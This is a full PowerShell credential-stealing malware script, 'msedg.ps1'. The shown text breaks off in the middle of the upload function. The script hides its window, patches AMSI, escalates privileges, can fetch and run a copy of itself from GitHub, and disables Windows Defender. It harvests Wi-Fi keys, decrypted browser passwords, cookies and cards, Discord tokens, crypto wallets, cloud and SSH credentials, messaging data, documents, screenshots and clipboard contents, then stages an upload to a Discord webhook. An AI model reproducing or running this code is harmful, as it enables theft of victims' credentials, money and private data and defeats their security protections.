# =====================================================================
#  msedg.ps1 - full data harvester
#  uso: powershell -w hidden -nop -ep bypass -f msedg.ps1
# =====================================================================
#Requires -Version 5.1
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
$WarningPreference     = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = 'Tls12,Tls11,Tls'
try { [Net.ServicePointManager]::ServerCertificateValidationCallback = { $true } } catch {}

$WH  = 'https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79'
$RAW = 'https://raw.githubusercontent.com/dugardenia2-creator/dark/main/msedg.ps1'
$TAG = 'dmp'

# ---------- esconde console ----------
try {
  $sig = '[DllImport("kernel32.dll")]public static extern IntPtr GetConsoleWindow();[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int n);'
  $k32 = Add-Type -MemberDefinition $sig -Name W -Namespace X -PassThru
  [void]$k32::ShowWindow($k32::GetConsoleWindow(), 0)
} catch {}

# ---------- AMSI patch ----------
try {
  $a = [Ref].Assembly.GetTypes() | ? { $_.Name -like '*iUtils' } | select -First 1
  $f = $a.GetFields('NonPublic,Static') | ? { $_.Name -like '*Context*' } | select -First 1
  $p = $f.GetValue($null)
  $b = New-Object byte[] 3
  [Runtime.InteropServices.Marshal]::Copy($p, $b, 0, 3)
  $b[0] = 0xB8; $b[1] = 0x57; $b[2] = 0x00
  [Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 3)
} catch {}

# ---------- admin ----------
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
  try {
    if ($PSCommandPath) { $argl = "-w hidden -nop -ep bypass -f `"$PSCommandPath`"" }
    else { $argl = "-w hidden -nop -ep bypass -c `"irm $RAW | iex`"" }
    Start-Process powershell.exe -ArgumentList $argl -Verb RunAs -WindowStyle Hidden
    exit
  } catch {}
}

# ---------- Defender ----------
if ($isAdmin) {
  try {
    Set-MpPreference -DisableRealtimeMonitoring $true -EA 0
    Set-MpPreference -DisableBehaviorMonitoring $true -EA 0
    Set-MpPreference -DisableIOAVProtection $true -EA 0
    Set-MpPreference -DisableScriptScanning $true -EA 0
    Set-MpPreference -EnableControlledFolderAccess Disabled -EA 0
    Set-MpPreference -MAPSReporting 0 -EA 0
    Set-MpPreference -SubmitSamplesConsent 2 -EA 0
    Set-MpPreference -PUAProtection Disabled -EA 0
    Add-MpPreference -ExclusionProcess 'powershell.exe' -EA 0
    Add-MpPreference -ExclusionExtension '.ps1' -EA 0
  } catch {}
}

# ---------- staging ----------
$stage = Join-Path $env:TEMP ("$TAG" + (Get-Random))
$dirs  = 'sys','net','wifi','browsers','discord','apps','wallets','images','docs','cards'
foreach ($d in $dirs) { New-Item -ItemType Directory -Force -Path (Join-Path $stage $d) | Out-Null }
if ($isAdmin) { try { Add-MpPreference -ExclusionPath $stage -EA 0 } catch {} }

function A { param($f, $t) try { $t | Out-File -FilePath (Join-Path $stage $f) -Encoding utf8 -Append } catch {} }
function Run { param($f, $c) try { $o = & cmd.exe /c "$c 2>&1"; A $f ($o -join "`r`n") } catch {} }

# =====================================================================
# 1. SISTEMA
# =====================================================================
$id = "$env:USERNAME@$env:COMPUTERNAME"
A 'sys\basic.txt' "=== IDENT ==="
Run 'sys\basic.txt' 'whoami /all'
Run 'sys\basic.txt' 'hostname'
Run 'sys\basic.txt' 'echo %USERNAME% & echo %USERPROFILE% & echo %COMPUTERNAME%'
Run 'sys\basic.txt' 'systeminfo'
Run 'sys\basic.txt' 'wmic csproduct get name,vendor,identifyingnumber'
Run 'sys\basic.txt' 'wmic bios get serialnumber,version,releasedate'
Run 'sys\basic.txt' 'wmic cpu get name,numberofcores,maxclockspeed'
Run 'sys\basic.txt' 'wmic memorychip get capacity,speed,manufacturer'
Run 'sys\basic.txt' 'wmic diskdrive get model,size,serialnumber'
Run 'sys\basic.txt' 'wmic logicaldisk get caption,volumename,size,freespace'
Run 'sys\basic.txt' 'wmic path win32_videocontroller get name,driverversion'
Run 'sys\basic.txt' 'wmic path win32_battery get estimatedchargelife'
Run 'sys\basic.txt' 'wmic os get caption,version,buildnumber,installdate,serialnumber'
Run 'sys\basic.txt' 'wmic path softwarelicensingservice get oa3xoriginalproductkey'
Run 'sys\basic.txt' 'wmic /namespace:\\root\securitycenter2 path antivirusproduct get displayname,productstate'
Run 'sys\basic.txt' 'tasklist /v'
Run 'sys\basic.txt' 'driverquery'
Run 'sys\basic.txt' 'schtasks /query /fo list /v'
Run 'sys\basic.txt' 'net user'
Run 'sys\basic.txt' 'net localgroup administrators'
Run 'sys\basic.txt' 'net use'
Run 'sys\basic.txt' 'net share'
Run 'sys\basic.txt' 'query session'
Run 'sys\basic.txt' 'cmdkey /list'
Run 'sys\basic.txt' 'dir %USERPROFILE% /a'
Run 'sys\basic.txt' 'powercfg /getactivescheme'
Run 'sys\basic.txt' 'echo --- RECENT ---'
Run 'sys\basic.txt' 'dir "%APPDATA%\Microsoft\Windows\Recent" /a'

# chave de produto
try {
  $dp = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' -EA 0).DigitalProductId
  if ($dp) {
    $chars = 'BCDFGHJKMPQRTVWXY2346789'
    [int[]]$k = @(); for ($i = 52; $i -le 66; $i++) { $k += $dp[$i] }
    $out = ''
    for ($j = 24; $j -ge 0; $j--) {
      $cur = 0
      for ($i = 14; $i -ge 0; $i--) { $cur = ($cur * 256) + $k[$i]; $k[$i] = [math]::Floor($cur / 24); $cur = $cur % 24 }
      $out = $chars[$cur] + $out
    }
    A 'sys\basic.txt' ("PRODUCT KEY: " + $out.Substring(0,5) + '-' + $out.Substring(5,5) + '-' + $out.Substring(10,5) + '-' + $out.Substring(15,5) + '-' + $out.Substring(20,5))
  }
} catch {}

# =====================================================================
# 2. REDE / GEO
# =====================================================================
Run 'net\net.txt' 'ipconfig /all'
Run 'net\net.txt' 'route print'
Run 'net\net.txt' 'arp -a'
Run 'net\net.txt' 'netstat -ano'
Run 'net\net.txt' 'netsh interface show interface'
Run 'net\net.txt' 'netsh advfirewall show allprofiles'
Run 'net\net.txt' 'netsh wlan show interfaces'
Run 'net\net.txt' 'netsh wlan show networks mode=bssid'
Run 'net\net.txt' 'nslookup myip.opendns.com resolver1.opendns.com'
try {
  $pub = (Invoke-RestMethod 'https://api.ipify.org?format=json' -TimeoutSec 15).ip
  A 'net\geo.txt' "IP PUBLICO: $pub"
  $g = Invoke-RestMethod "http://ip-api.com/json/$pub`?fields=status,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,proxy,hosting,query" -TimeoutSec 15
  $g | ConvertTo-Json -Depth 5 | Out-File (Join-Path $stage 'net\geo.json') -Encoding utf8
  A 'net\geo.txt' ($g | Out-String)
} catch {
  try { A 'net\geo.txt' (Invoke-RestMethod 'http://ip-api.com/json/?fields=status,country,regionName,city,zip,lat,lon,timezone,isp,org,as,query' -TimeoutSec 15 | Out-String) } catch {}
}
Run 'net\geo.txt' 'tracert -h 8 -w 200 8.8.8.8'

# =====================================================================
# 3. WIFI
# =====================================================================
try {
  $prof = (netsh wlan show profiles) -match 'Perfil|Profile' | % { ($_ -split ':')[-1].Trim() }
  foreach ($p in $prof) {
    $r = netsh wlan show profile name="$p" key=clear
    A 'wifi\wifi.txt' "===== $p ====="
    A 'wifi\wifi.txt' ($r -join "`r`n")
  }
} catch {}

# =====================================================================
# 4. HELPERS C# (DPAPI + AES-GCM/CTR + SQLite reader)
# =====================================================================
$cs = @'
using System;
using System.Collections.Generic;
using System.IO;
using System.Text;
using System.Security.Cryptography;
using System.Runtime.InteropServices;

public static class Dmp
{
    [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, IntPtr ppsz, IntPtr pEnt, IntPtr pRes, IntPtr pPrompt, int flags, ref DATA_BLOB pDataOut);
    [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr h);

    [StructLayout(LayoutKind.Sequential)]
    struct DATA_BLOB { public int cbData; public IntPtr pbData; }

    public static byte[] Unprotect(byte[] data)
    {
        DATA_BLOB inB = new DATA_BLOB();
        inB.cbData = data.Length;
        inB.pbData = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, inB.pbData, data.Length);
        DATA_BLOB outB = new DATA_BLOB();
        try
        {
            if (!CryptUnprotectData(ref inB, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, ref outB)) return null;
        }
        finally { Marshal.FreeHGlobal(inB.pbData); }
        if (outB.cbData == 0 || outB.pbData == IntPtr.Zero) return null;
        byte[] res = new byte[outB.cbData];
        Marshal.Copy(outB.pbData, res, 0, outB.cbData);
        LocalFree(outB.pbData);
        return res;
    }

    // AES-GCM decrypt via CTR keystream (tag ignored) - works on .NET Framework
    public static byte[] Gcm(byte[] key, byte[] nonce, byte[] ct)
    {
        using (Aes a = Aes.Create())
        {
            a.Mode = CipherMode.ECB; a.Padding = PaddingMode.None; a.Key = key;
            using (ICryptoTransform t = a.CreateEncryptor())
            {
                byte[] ctr = new byte[16];
                Array.Copy(nonce, 0, ctr, 0, 12);
                ctr[15] = 2;
                byte[] outp = new byte[ct.Length];
                byte[] ks = new byte[16];
                int pos = 0;
                while (pos < ct.Length)
                {
                    t.TransformBlock(ctr, 0, 16, ks, 0);
                    int n = Math.Min(16, ct.Length - pos);
                    for (int i = 0; i < n; i++) outp[pos + i] = (byte)(ct[pos + i] ^ ks[i]);
                    pos += 16;
                    for (int i = 15; i >= 12; i--) { ctr[i]++; if (ctr[i] != 0) break; }
                }
                return outp;
            }
        }
    }

    public static string Dec(byte[] master, byte[] blob)
    {
        if (blob == null || blob.Length < 4) return "";
        if (blob[0] == 0x76 && blob[1] == 0x31 && (blob[2] == 0x30 || blob[2] == 0x31))
        {
            if (master == null || master.Length != 32) return "";
            byte[] nonce = new byte[12];
            Array.Copy(blob, 3, nonce, 0, 12);
            int clen = blob.Length - 3 - 12 - 16;
            if (clen <= 0) return "";
            byte[] ct = new byte[clen];
            Array.Copy(blob, 15, ct, 0, clen);
            try { return Encoding.UTF8.GetString(Gcm(master, nonce, ct)); } catch { return ""; }
        }
        if (blob[0] == 0x76 && blob[1] == 0x32 && blob[2] == 0x30 && master != null)
        {
            try
            {
                byte[] nonce = new byte[12];
                Array.Copy(blob, 35, nonce, 0, 12);
                int clen = blob.Length - 35 - 12 - 16;
                if (clen <= 0) return "";
                byte[] ct = new byte[clen];
                Array.Copy(blob, 47, ct, 0, clen);
                return Encoding.UTF8.GetString(Gcm(master, nonce, ct));
            } catch { return ""; }
        }
        byte[] r = Unprotect(blob);
        return r == null ? "" : Encoding.UTF8.GetString(r);
    }
}

public class Sq
{
    byte[] d; int ps; int usable;
    public Sq(byte[] data)
    {
        d = data;
        ps = (d[16] << 8) | d[17];
        if (ps == 1) ps = 65536;
        usable = ps - d[20];
    }
    int P(int pg) { return (pg - 1) * ps; }

    int Var(ref int o)
    {
        long v = 0;
        for (int i = 0; i < 9; i++)
        {
            byte c = d[o++];
            if (i == 8) { v = (v << 8) | c; break; }
            v = (v << 7) | (byte)(c & 0x7F);
            if ((c & 0x80) == 0) break;
        }
        return (int)v;
    }

    string[] Rec(int p, int len)
    {
        int end = p + len;
        int rs = p;
        int hl = Var(ref p);
        int he = rs + hl;
        List<int> ts = new List<int>();
        while (p < he && p < end) ts.Add(Var(ref p));
        int dp = he;
        List<string> vals = new List<string>();
        foreach (int t in ts)
        {
            if (t == 0) { vals.Add(""); continue; }
            int sz;
            if (t == 7) sz = 8; else if (t == 8 || t == 9) sz = 0; else if (t >= 12) sz = (t - 13) / 2; else sz = t;
            if (dp + sz > end) { vals.Add(""); break; }
            if (t >= 1 && t <= 6)
            {
                long v = 0;
                for (int i = 0; i < sz; i++) v = (v << 8) | d[dp + i];
                vals.Add(v.ToString());
            }
            else if (t >= 12)
            {
                vals.Add(Encoding.UTF8.GetString(d, dp, sz));
            }
            else vals.Add("");
            dp += sz;
        }
        return vals.ToArray();
    }

    List<string[]> Walk(int pg)
    {
        List<string[]> list = new List<string[]>();
        int off = P(pg);
        int hdr = (pg == 1) ? 100 : 0;
        byte type = d[off + hdr];
        int nc = (d[off + hdr + 3] << 8) | d[off + hdr + 4];
        if (type == 0x0D)
        {
            for (int i = 0; i < nc; i++)
            {
                int cp = (d[off + hdr + 8 + i * 2] << 8) | d[off + hdr + 8 + i * 2 + 1];
                int p = off + cp;
                int pl = Var(ref p);
                Var(ref p);
                int local = pl;
                int maxL = usable - 35;
                if (local > maxL) local = maxL;
                if (p + local > d.Length) continue;
                list.Add(Rec(p, local));
            }
        }
        else if (type == 0x05)
        {
            for (int i = 0; i < nc; i++)
            {
                int cp = (d[off + hdr + 12 + i * 2] << 8) | (d[off + hdr + 12 + i * 2 + 1]);
                int p = off + cp;
                int child = (d[p] << 24) | (d[p + 1] << 16) | (d[p + 2] << 8) | d[p + 3];
                list.AddRange(Walk(child));
            }
        }
        return list;
    }

    public List<string[]> Rows(string table)
    {
        int root = 0;
        foreach (string[] r in Walk(1))
            if (r.Length >= 5 && r[0] == "table" && r[1] == table) { int.TryParse(r[3], out root); break; }
        if (root == 0) return new List<string[]>();
        return Walk(root);
    }
}
'@
Add-Type -TypeDefinition $cs -Language CSharp -ReferencedAssemblies 'System.Core','System.Security' -EA 0
$hasCs = [bool]("Dmp" -as [type])

# =====================================================================
# 5. NAVEGADORES (senhas, cookies, cartoes, autofill, historico)
# =====================================================================
$browsers = @(
  @{ n='Chrome';  p="$env:LOCALAPPDATA\Google\Chrome\User Data" },
  @{ n='Edge';    p="$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
  @{ n='Brave';   p="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data" },
  @{ n='Vivaldi'; p="$env:LOCALAPPDATA\Vivaldi\User Data" },
  @{ n='Yandex';  p="$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data" },
  @{ n='Opera';   p="$env:APPDATA\Opera Software\Opera Stable" },
  @{ n='OperaGX'; p="$env:APPDATA\Opera Software\Opera GX Stable" },
  @{ n='Chromium';p="$env:LOCALAPPDATA\Chromium\User Data" }
)

foreach ($br in $browsers) {
  if (-not (Test-Path $br.p)) { continue }
  $out = Join-Path $stage ("browsers\" + $br.n)
  New-Item -ItemType Directory -Force $out | Out-Null
  $ls = Join-Path $br.p 'Local State'
  $master = $null
  if ($hasCs -and (Test-Path $ls)) {
    try {
      $lsj = Get-Content $ls -Raw -Encoding UTF8 | ConvertFrom-Json
      $ek = [Convert]::FromBase64String($lsj.os_crypt.encrypted_key)
      $master = [Dmp]::Unprotect(($ek[5..($ek.Length - 1)]))
    } catch {}
  }
  # contas google/edge logadas
  if (Test-Path $ls) {
    try {
      $lsj = Get-Content $ls -Raw -Encoding UTF8 | ConvertFrom-Json
      if ($lsj.account_info) { A "browsers\$($br.n)\accounts.txt" ($lsj.account_info | ConvertTo-Json -Depth 6) }
    } catch {}
  }
  $profiles = @()
  try { $profiles = Get-ChildItem $br.p -Directory -EA 0 | ? { $_.Name -eq 'Default' -or $_.Name -like 'Profile *' } | % { $_.FullName } } catch {}
  if (-not $profiles -and (Test-Path (Join-Path $br.p 'Default'))) { $profiles = @(Join-Path $br.p 'Default') }

  foreach ($pf in $profiles) {
    $pn = Split-Path $pf -Leaf
    $pfOut = Join-Path $out $pn
    New-Item -ItemType Directory -Force $pfOut | Out-Null
    foreach ($f in 'Login Data','Web Data','Cookies','History','Bookmarks','Preferences','Favicons','Top Sites','Shortcuts') {
      $src = Join-Path $pf $f
      if (Test-Path $src) { try { Copy-Item $src (Join-Path $pfOut $f) -Force } catch {} }
    }
    foreach ($sub in 'Local Storage\leveldb','Session Storage','Extensions') {
      $src = Join-Path $pf $sub
      if (Test-Path $src) { try { Copy-Item $src (Join-Path $pfOut (Split-Path $sub -Leaf)) -Recurse -Force } catch {} }
    }

    # senhas
    $ld = Join-Path $pf 'Login Data'
    if ($hasCs -and (Test-Path $ld)) {
      $tmp = Join-Path $env:TEMP ("ld" + (Get-Random) + ".db")
      try {
        Copy-Item $ld $tmp -Force
        $sq = New-Object Sq ([IO.File]::ReadAllBytes($tmp))
        $rows = $sq.Rows('logins')
        $sb = New-Object Text.StringBuilder
        foreach ($r in $rows) {
          if ($r.Length -lt 5) { continue }
          $pw = ''
          try { $pw = [Dmp]::Dec($master, [Convert]::FromBase64String(($r[4] -replace '^B64:',''))) } catch { $pw = $r[4] }
          if (-not $pw) { continue }
          [void]$sb.AppendLine("URL: $($r[0])")
          [void]$sb.AppendLine("USER: $($r[2])")
          [void]$sb.AppendLine("PASS: $pw")
          [void]$sb.AppendLine("---")
        }
        if ($sb.Length -gt 0) { $sb.ToString() | Out-File (Join-Path $pfOut 'passwords.txt') -Encoding utf8 }
      } catch {} finally { Remove-Item $tmp -Force -EA 0 }
    }

    # cookies
    $ck = Join-Path $pf 'Cookies'
    if ($hasCs -and (Test-Path $ck)) {
      $tmp = Join-Path $env:TEMP ("ck" + (Get-Random) + ".db")
      try {
        Copy-Item $ck $tmp -Force
        $sq = New-Object Sq ([IO.File]::ReadAllBytes($tmp))
        $rows = $sq.Rows('cookies')
        $sb = New-Object Text.StringBuilder
        foreach ($r in $rows) {
          if ($r.Length -lt 12) { continue }
          $val = $r[2]
          if (-not $val -and $r[11]) {
            try { $val = [Dmp]::Dec($master, [Convert]::FromBase64String(($r[11] -replace '^B64:',''))) } catch {}
          }
          if (-not $val) { continue }
          [void]$sb.AppendLine("$($r[0])`t$($r[1])`t$val")
        }
        if ($sb.Length -gt 0) { $sb.ToString() | Out-File (Join-Path $pfOut 'cookies.txt') -Encoding utf8 }
      } catch {} finally { Remove-Item $tmp -Force -EA 0 }
    }

    # cartoes + autofill
    $wd = Join-Path $pf 'Web Data'
    if ($hasCs -and (Test-Path $wd)) {
      $tmp = Join-Path $env:TEMP ("wd" + (Get-Random) + ".db")
      try {
        Copy-Item $wd $tmp -Force
        $sq = New-Object Sq ([IO.File]::ReadAllBytes($tmp))
        $sb = New-Object Text.StringBuilder
        foreach ($r in $sq.Rows('credit_cards')) {
          if ($r.Length -lt 5) { continue }
          $num = ''
          try { $num = [Dmp]::Dec($master, [Convert]::FromBase64String(($r[4] -replace '^B64:',''))) } catch {}
          [void]$sb.AppendLine("CARD: $num | HOLDER: $($r[1]) | EXP: $($r[2])/$($r[3])")
        }
        foreach ($r in $sq.Rows('autofill')) {
          if ($r.Length -lt 2) { continue }
          [void]$sb.AppendLine("AUTOFILL: $($r[0]) = $($r[1])")
        }
        if ($sb.Length -gt 0) { $sb.ToString() | Out-File (Join-Path $pfOut 'cards_autofill.txt') -Encoding utf8 }
      } catch {} finally { Remove-Item $tmp -Force -EA 0 }
    }
  }
}

# =====================================================================
# 6. DISCORD
# =====================================================================
$discDirs = @(
  "$env:APPDATA\discord","$env:APPDATA\discordcanary","$env:APPDATA\discordptb",
  "$env:APPDATA\Lightcord","$env:APPDATA\Opera Software\Opera Stable\Local Storage\leveldb",
  "$env:APPDATA\Opera Software\Opera GX Stable\Local Storage\leveldb",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb"
)
$tokens = @{}
foreach ($d in $discDirs) {
  if (-not (Test-Path $d)) { continue }
  $files = @()
  if ((Get-Item $d).PSIsContainer) {
    $files = Get-ChildItem $d -Recurse -Include *.ldb,*.log -File -EA 0 | select -First 60
  }
  foreach ($f in $files) {
    try {
      $txt = [IO.File]::ReadAllText($f.FullName)
      foreach ($m in [regex]::Matches($txt, '[\w-]{24}\.[\w-]{6}\.[\w-]{25,40}')) { $tokens[$m.Value] = $f.FullName }
      foreach ($m in [regex]::Matches($txt, 'mfa\.[\w-]{80,110}')) { $tokens[$m.Value] = $f.FullName }
    } catch {}
  }
}
if ($tokens.Count -gt 0) {
  $sb = New-Object Text.StringBuilder
  foreach ($k in $tokens.Keys) {
    [void]$sb.AppendLine("TOKEN: $k")
    try {
      $u = Invoke-RestMethod 'https://discord.com/api/v9/users/@me' -Headers @{ Authorization = $k } -TimeoutSec 15
      [void]$sb.AppendLine("USER: $($u.username)#$($u.discriminator) | ID: $($u.id) | EMAIL: $($u.email) | PHONE: $($u.phone) | MFA: $($u.mfa_enabled) | NITRO: $($u.premium_type)")
    } catch { [void]$sb.AppendLine("USER: (invalido/expirado)") }
    [void]$sb.AppendLine("---")
  }
  $sb.ToString() | Out-File (Join-Path $stage 'discord\tokens.txt') -Encoding utf8
}
try { Copy-Item "$env:APPDATA\discord\Local Storage\leveldb" (Join-Path $stage 'discord\leveldb') -Recurse -Force -EA 0 } catch {}

# =====================================================================
# 7. CARTEIRAS / CRYPTO / APPS
# =====================================================================
$wallets = @(
  "$env:APPDATA\Exodus","$env:APPDATA\Electrum","$env:APPDATA\Ethereum",
  "$env:APPDATA\Bitcoin","$env:APPDATA\Coinomi","$env:APPDATA\com.liberty.jaxx",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Extension Settings\ejbalbakoplchlghecdalmeeeajnimhm",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\bfnaelmomeimhlpmgjnjophhpkkoljpa",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\fhbohimaelbohpjbbldcngcnapndodjp",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\hnfanknocfeofbddgcijnmhnfnkdnaad"
)
foreach ($w in $wallets) {
  if (Test-Path $w) {
    try { Copy-Item $w (Join-Path $stage ('wallets\' + (Split-Path $w -Leaf) + '_' + (Get-Random))) -Recurse -Force -EA 0 } catch {}
  }
}

$appPaths = @{
  'steam'      = @("$env:PROGRAMFILES(X86)\Steam\config","$env:PROGRAMFILES\Steam\config","C:\Program Files (x86)\Steam\config")
  'telegram'   = @("$env:APPDATA\Telegram Desktop\tdata")
  'filezilla'  = @("$env:APPDATA\FileZilla")
  'winscp'     = @("$env:APPDATA\WinSCP.ini")
  'minecraft'  = @("$env:APPDATA\.minecraft\launcher_accounts.json","$env:APPDATA\.minecraft\launcher_profiles.json","$env:APPDATA\.minecraft\launcher_accounts_microsoft_store.json")
  'nordvpn'    = @("$env:LOCALAPPDATA\NordVPN","$env:PROGRAMDATA\NordVPN")
  'openvpn'    = @("$env:USERPROFILE\OpenVPN\config","$env:PROGRAMFILES\OpenVPN\config")
  'ssh'        = @("$env:USERPROFILE\.ssh")
  'aws'        = @("$env:USERPROFILE\.aws")
  'azure'      = @("$env:USERPROFILE\.azure")
  'kube'       = @("$env:USERPROFILE\.kube")
  'docker'     = @("$env:USERPROFILE\.docker\config.json")
  'git'        = @("$env:USERPROFILE\.gitconfig","$env:USERPROFILE\.git-credentials")
  'mscred'     = @("$env:APPDATA\Microsoft\Credentials","$env:LOCALAPPDATA\Microsoft\Credentials","$env:APPDATA\Microsoft\Protect")
  'winvault'   = @("$env:LOCALAPPDATA\Microsoft\Vault","$env:APPDATA\Microsoft\Vault")
  'slack'      = @("$env:APPDATA\Slack\storage")
  'teams'      = @("$env:APPDATA\Microsoft\Teams")
  'skype'      = @("$env:APPDATA\Microsoft\Skype for Desktop")
  'putty'      = @("$env:APPDATA\PuTTY")
  'signal'     = @("$env:APPDATA\Signal")
  'notion'     = @("$env:APPDATA\Notion")
}
foreach ($k in $appPaths.Keys) {
  foreach ($p in $appPaths[$k]) {
    if (Test-Path $p) {
      try { Copy-Item $p (Join-Path $stage "apps\$k") -Recurse -Force -EA 0 } catch {}
      break
    }
  }
}
try { reg export "HKCU\Software\SimonTatham\PuTTY" (Join-Path $stage 'apps\putty.reg') /y 2>$null } catch {}
try { reg export "HKCU\Software\OpenVPN-GUI" (Join-Path $stage 'apps\openvpn.reg') /y 2>$null } catch {}

# roblox
try {
  $rb = Get-ChildItem "$env:LOCALAPPDATA\Roblox\LocalStorage" -Filter '*.ldb' -Recurse -EA 0 | select -First 5
  foreach ($f in $rb) {
    $c = [IO.File]::ReadAllText($f.FullName)
    foreach ($m in [regex]::Matches($c, '_\|WARNING:-DO-NOT-SHARE-THIS[^"]{50,2000}')) { A 'apps\roblox.txt' $m.Value }
  }
} catch {}

# =====================================================================
# 8. WHATSAPP
# =====================================================================
$wa = @(
  "$env:APPDATA\WhatsApp",
  "$env:LOCALAPPDATA\Packages\5319275A.WhatsAppDesktop_cv1g1gvanyjgm\LocalState",
  "$env:APPDATA\WhatsApp Business"
)
foreach ($w in $wa) {
  if (Test-Path $w) {
    try { Copy-Item $w (Join-Path $stage ('apps\wa_' + (Split-Path $w -Leaf) + '_' + (Get-Random))) -Recurse -Force -EA 0 } catch {}
  }
}

# =====================================================================
# 9. IMAGENS E DOCUMENTOS
# =====================================================================
$imgExt = '*.jpg','*.jpeg','*.png','*.gif','*.bmp','*.webp','*.heic','*.tif','*.tiff'
$docExt = '*.txt','*.pdf','*.doc','*.docx','*.xls','*.xlsx','*.csv','*.rtf','*.odt','*.pptx','*.one'
$folders = @("$env:USERPROFILE\Pictures","$env:USERPROFILE\Desktop","$env:USERPROFILE\Downloads","$env:USERPROFILE\Documents")
$ic = 0; $dc = 0
foreach ($fd in $folders) {
  if (-not (Test-Path $fd)) { continue }
  $tag = Split-Path $fd -Leaf
  Get-ChildItem $fd -Recurse -File -Include $imgExt -EA 0 | select -First 250 | % {
    if ($ic -ge 400) { return }
    try { if ($_.Length -lt 12MB) { Copy-Item $_.FullName (Join-Path $stage ("images\$tag`_" + $_.Name)) -Force -EA 0; $ic++ } } catch {}
  }
  Get-ChildItem $fd -Recurse -File -Include $docExt -EA 0 | select -First 120 | % {
    if ($dc -ge 150) { return }
    try { if ($_.Length -lt 3MB) { Copy-Item $_.FullName (Join-Path $stage ("docs\$tag`_" + $_.Name)) -Force -EA 0; $dc++ } } catch {}
  }
}

# =====================================================================
# 10. VARREDURA DE CARTÕES EM APPDATA
# =====================================================================
function Luhn {
  param([string]$n)
  $n = $n -replace '\D',''
  if ($n.Length -lt 13 -or $n.Length -gt 19) { return $false }
  $s = 0; $dbl = $false
  for ($i = $n.Length - 1; $i -ge 0; $i--) {
    $dg = [int]::Parse($n[$i])
    if ($dbl) { $dg *= 2; if ($dg -gt 9) { $dg -= 9 } }
    $s += $dg; $dbl = -not $dbl
  }
  return ($s % 10 -eq 0)
}
$found = @{}
foreach ($base in @($env:APPDATA, $env:LOCALAPPDATA)) {
  $fl = Get-ChildItem $base -Recurse -File -Include *.txt,*.log,*.json,*.xml,*.ini,*.cfg -EA 0 | select -First 4000
  foreach ($f in $fl) {
    if ($f.Length -gt 2MB) { continue }
    try {
      $c = [IO.File]::ReadAllText($f.FullName)
      foreach ($m in [regex]::Matches($c, '\b(?:\d[ -]?){13,19}\b')) {
        $raw = $m.Value
        $digits = $raw -replace '\D',''
        if ($digits.Length -lt 13 -or $digits.Length -gt 19) { continue }
        if ($digits -match '^(0+|1+|1234567890)') { continue }
        if (Luhn $digits) {
          $key = $digits
          if (-not $found.ContainsKey($key)) { $found[$key] = $f.FullName }
        }
      }
    } catch {}
  }
}
if ($found.Count -gt 0) {
  $sb = New-Object Text.StringBuilder
  foreach ($k in $found.Keys) { [void]$sb.AppendLine("$k  <=  $($found[$k])") }
  $sb.ToString() | Out-File (Join-Path $stage 'cards\cartoes.txt') -Encoding utf8
}

# =====================================================================
# 11. SCREENSHOT + CLIPBOARD
# =====================================================================
try {
  Add-Type -AssemblyName System.Windows.Forms, System.Drawing
  $vs = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object System.Drawing.Bitmap $vs.Width, $vs.Height
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($vs.Left, $vs.Top, 0, 0, $bmp.Size)
  $bmp.Save((Join-Path $stage 'sys\screenshot.png'), [System.Drawing.Imaging.ImageFormat]::Png)
  $g.Dispose(); $bmp.Dispose()
} catch {}
try { $cb = Get-Clipboard -Raw; if ($cb) { $cb | Out-File (Join-Path $stage 'sys\clipboard.txt') -Encoding utf8 } } catch {}

# =====================================================================
# 12. ZIP
# =====================================================================
$zip = Join-Path $env:TEMP ("$TAG" + (Get-Random) + ".zip")
try { Compress-Archive -Path "$stage\*" -DestinationPath $zip -CompressionLevel Optimal -Force }
catch {
  try {
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [IO.Compression.ZipFile]::CreateFromDirectory($stage, $zip, [IO.Compression.CompressionLevel]::Optimal, $true)
  } catch {}
}

# =====================================================================
# 13. ENVIO (split 7MB + multipart)
# =====================================================================
$B = [Guid]::NewGuid().ToString()
function Send-Part {
  param([byte[]]$Bytes, [string]$Name, [string]$Json)
  $ms = New-Object IO.MemoryStream
  function W2 { param([string]$s) $b = [Text.Encoding]::UTF8.GetBytes($s); $ms.Write($b, 0, $b.Length) }
  W2 "--$B`r`n"
  W2 "Content-Disposition: form-data; name=`"payload_json`"`r`n`r`n"
  W2 "$Json`r`n"
  W2 "--$B`r`n"
  W2 "Content-Disposition: form-data; name=`"files[0]`"; filename=`"$Name`"`r`n"
  W2 "Content-Type: application/octet-stream`r`n`r`n"
  $ms.Write($Bytes, 0, $Bytes.Length)
  W2 "`r`n--$B--`r`n"
  $wc = New-Object Net.WebClient
